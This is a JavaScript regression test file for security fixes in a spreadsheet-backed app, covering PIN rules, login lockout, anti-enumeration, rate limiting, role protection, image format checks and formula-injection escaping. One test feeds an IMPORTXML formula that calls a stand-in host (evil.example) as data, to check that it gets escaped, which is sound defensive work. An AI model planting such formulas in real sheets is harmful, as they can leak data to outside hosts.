"use strict";

// Regression tests for the security audit fixes: PIN policy, login
// lockout / username enumeration, current-PIN rate limiting, Admin rename
// protection, profile-picture format, formula injection, dead aliases.

const test = require("node:test");
const assert = require("node:assert/strict");
const { loadBackend } = require("./load-backend.js");
const { createCache } = require("./stubs.js");

function setup() {
  const ctx = loadBackend();
  const cache = createCache();
  ctx.CacheService.getScriptCache = () => cache;
  ctx.setupDatabase();
  return ctx;
}

function addUserRow(ctx, username, pin, role) {
  ctx.getUsersSheet_().appendRow([
    username, username, ctx.hashPin_(pin), role || "User", "Active",
    "[]", "[]", "", "", "", "now", "now", 0,
  ]);
  ctx.cacheClear_("user");
}

test("new PINs must be 6+ chars and not common/sequential/repeated", () => {
  const ctx = loadBackend();
  for (const weak of ["12345", "1234", "123456", "000000", "111111", "654321",
    "121212", "abcabc", "abcdef", "password", "qwerty", "12345678"]) {
    assert.equal(ctx.normalizePin_(weak), null, weak + " must be rejected");
    assert.equal(ctx.isValidPin_(weak), false, weak);
  }
  for (const ok of ["word1234", "839201", "x7k9p2", "hisab#2026"]) {
    assert.equal(ctx.normalizePin_(ok), ok, ok + " must be accepted");
  }
  assert.equal(ctx.MIN_PIN_LENGTH, 6);
});

test("existing weak PIN still logs in but is flagged pinChangeRequired", () => {
  const ctx = setup();
  addUserRow(ctx, "legacy", "1234", "User");
  const res = ctx.loginUser("legacy", "1234");
  assert.equal(res.status, "SUCCESS", res.message);
  assert.equal(res.pinChangeRequired, true);
  assert.equal(res.user.pinChangeRequired, true);

  addUserRow(ctx, "modern", "word1234", "User");
  const res2 = ctx.loginUser("modern", "word1234");
  assert.equal(res2.status, "SUCCESS", res2.message);
  assert.equal(res2.pinChangeRequired, false);
});

test("unknown user, wrong PIN and locked account are indistinguishable", () => {
  const ctx = setup();
  addUserRow(ctx, "rafi", "word1234", "User");

  const unknown = ctx.loginUser("ghostuser", "whatever1");
  const wrong = ctx.loginUser("rafi", "wrongpass");
  assert.equal(unknown.status, "ERROR");
  assert.equal(unknown.message, wrong.message);
  assert.equal(unknown.code, wrong.code);

  // Failures count for unknown usernames too, and lockout uses the
  // exact same generic message (no enumeration oracle).
  for (let i = 0; i < 5; i++) ctx.loginUser("ghostuser", "whatever1");
  assert.equal(ctx.isLoginLocked_("ghostuser"), true);
  const lockedUnknown = ctx.loginUser("ghostuser", "whatever1");

  for (let i = 0; i < 5; i++) ctx.loginUser("rafi", "wrongpass");
  assert.equal(ctx.isLoginLocked_("rafi"), true);
  const lockedReal = ctx.loginUser("rafi", "word1234"); // even correct PIN
  assert.equal(lockedUnknown.message, wrong.message);
  assert.equal(lockedReal.message, wrong.message);

  // Admin unlock path clears the lock immediately.
  ctx.unlockUserLogin_("rafi");
  assert.equal(ctx.isLoginLocked_("rafi"), false);
  assert.equal(ctx.loginUser("rafi", "word1234").status, "SUCCESS");
});

test("lockout count is capped and attempts while locked do not extend it", () => {
  const ctx = setup();
  let puts = 0;
  const cache = ctx.CacheService.getScriptCache();
  const origPut = cache.put;
  cache.put = (k, v, ttl) => { if (k === "loginfail:capped") puts++; return origPut(k, v, ttl); };

  for (let i = 0; i < 5; i++) ctx.registerFailedLoginAttempt_("capped");
  assert.equal(ctx.readFailedLoginCount_("capped"), ctx.MAX_LOGIN_ATTEMPTS);
  const putsAtLock = puts;
  // Further failures while locked must not rewrite the entry (no extension).
  ctx.registerFailedLoginAttempt_("capped");
  ctx.registerFailedLoginAttempt_("capped");
  assert.equal(puts, putsAtLock);
  assert.equal(ctx.readFailedLoginCount_("capped"), ctx.MAX_LOGIN_ATTEMPTS);
});

test("progressive + global login delay grows and is capped", () => {
  const ctx = loadBackend();
  assert.equal(ctx.loginDelayMs_(0, 0), 0);
  assert.ok(ctx.loginDelayMs_(3, 0) > ctx.loginDelayMs_(1, 0));
  assert.ok(ctx.loginDelayMs_(1, ctx.GLOBAL_LOGIN_FAILURE_THRESHOLD) > ctx.loginDelayMs_(1, 0));
  assert.equal(ctx.loginDelayMs_(99, 99999), ctx.LOGIN_MAX_DELAY_MS);
});

test("current-PIN check in profile PIN change is rate-limited", () => {
  const ctx = setup();
  addUserRow(ctx, "selfsvc", "word1234", "User");
  for (let i = 0; i < 5; i++) {
    const r = ctx.updateUserProfile({ username: "selfsvc", currentPin: "wrongpass", pin: "newpass99" });
    assert.equal(r.status, "ERROR");
  }
  assert.equal(ctx.isPinCheckLocked_("selfsvc"), true);
  // Even the correct current PIN is refused while locked, same message.
  const locked = ctx.updateUserProfile({ username: "selfsvc", currentPin: "word1234", pin: "newpass99" });
  assert.equal(locked.status, "ERROR");
  // Weak new PIN is rejected by policy once unlocked.
  ctx.clearFailedLogins_("selfsvc");
  const weak = ctx.updateUserProfile({ username: "selfsvc", currentPin: "word1234", pin: "123456" });
  assert.equal(weak.status, "ERROR");
});

test("EDIT_USER holder cannot rename an Admin", () => {
  const ctx = loadBackend();
  const store = {
    boss: { Username: "boss", Role: "Admin", Status: "Active" },
    sara: { Username: "sara", Role: "Sub-Admin", Status: "Active" },
    rafi: { Username: "rafi", Role: "User", Status: "Active" },
  };
  ctx.getUserRecord_ = (u) => store[String(u || "").toLowerCase()] || null;
  ctx.logAudit = () => {};
  assert.ok(ctx.assertCanManageUser_("sara", "boss", { fullName: "=IMPORTXML(x)" }));
  assert.equal(ctx.assertCanManageUser_("sara", "rafi", { fullName: "Rafi" }), null);
  assert.equal(ctx.assertCanManageUser_("boss", "boss", { fullName: "Boss" }), null);
});

test("profile picture rejects SVG, allows png/jpeg/webp", () => {
  const ctx = loadBackend();
  assert.equal(ctx.isValidProfilePic_("data:image/svg+xml;base64,PHN2Zz48L3N2Zz4="), false);
  assert.equal(ctx.isValidProfilePic_("data:image/png;base64,iVBORw0KGgo="), true);
  assert.equal(ctx.isValidProfilePic_("data:image/jpeg;base64,/9j/4AAQ"), true);
  assert.equal(ctx.isValidProfilePic_("data:image/webp;base64,UklGRg=="), true);
  assert.equal(ctx.isValidProfilePic_("https://example.com/x.png"), false);
});

test("formula injection text is escaped for sheet writes", () => {
  const ctx = loadBackend();
  assert.equal(ctx.formulaSafeText_('=IMPORTXML("https://evil.example","//a")'),
    '\'=IMPORTXML("https://evil.example","//a")');
  assert.equal(ctx.formulaSafeText_("+2+2"), "'+2+2");
  assert.equal(ctx.formulaSafeText_("@SUM(A1)"), "'@SUM(A1)");
  assert.equal(ctx.formulaSafeText_("  =1+1"), "'  =1+1");
  assert.equal(ctx.formulaSafeText_("-42.5"), "-42.5"); // plain number stays data
  assert.equal(ctx.formulaSafeText_("Rasel"), "Rasel");
  assert.equal(ctx.formulaSafeText_(42), 42);
});

test("dead loan aliases are not routable; syncBatch excludes admin actions", () => {
  const ctx = loadBackend();
  assert.equal("createLoan" in ctx.ALLOWED_ACTIONS, false);
  assert.equal("addLoanPayment" in ctx.ALLOWED_ACTIONS, false);
  assert.equal("createLoan" in ctx.ACTION_PARAM_SCHEMAS, false);
  assert.equal("addLoanPayment" in ctx.ACTION_PARAM_SCHEMAS, false);
  assert.equal("addLoan" in ctx.ALLOWED_ACTIONS, true);
  assert.equal("addLoanRepayment" in ctx.ALLOWED_ACTIONS, true);
  for (const adminAction of ["addUser", "updateUser", "deleteUser", "resetPin",
    "importBackup", "getBackupData", "addCurrency", "updateUserPermissions",
    "updateUserWalletAccess", "setUserStatus", "changeUserRole", "runAuditCleanup"]) {
    assert.equal(adminAction in ctx.SYNC_BATCH_ACTIONS, false, adminAction);
  }
});

test("legacy plaintext PIN migrates to hash on login, then plaintext is gone", () => {
  const ctx = setup();
  ctx.getUsersSheet_().appendRow([
    "oldtimer", "Old Timer", "9876", "User", "Active",
    "[]", "[]", "", "", "", "now", "now", 0,
  ]);
  ctx.cacheClear_("user");
  const res = ctx.loginUser("oldtimer", "9876");
  assert.equal(res.status, "SUCCESS", res.message);
  assert.equal(res.pinChangeRequired, true);
  ctx.cacheClear_("user");
  const stored = ctx.getUserRecord_("oldtimer").PIN;
  assert.match(stored, /^pbkdf2-sha256:60000:/);
  assert.equal(stored.includes("9876"), false);
});
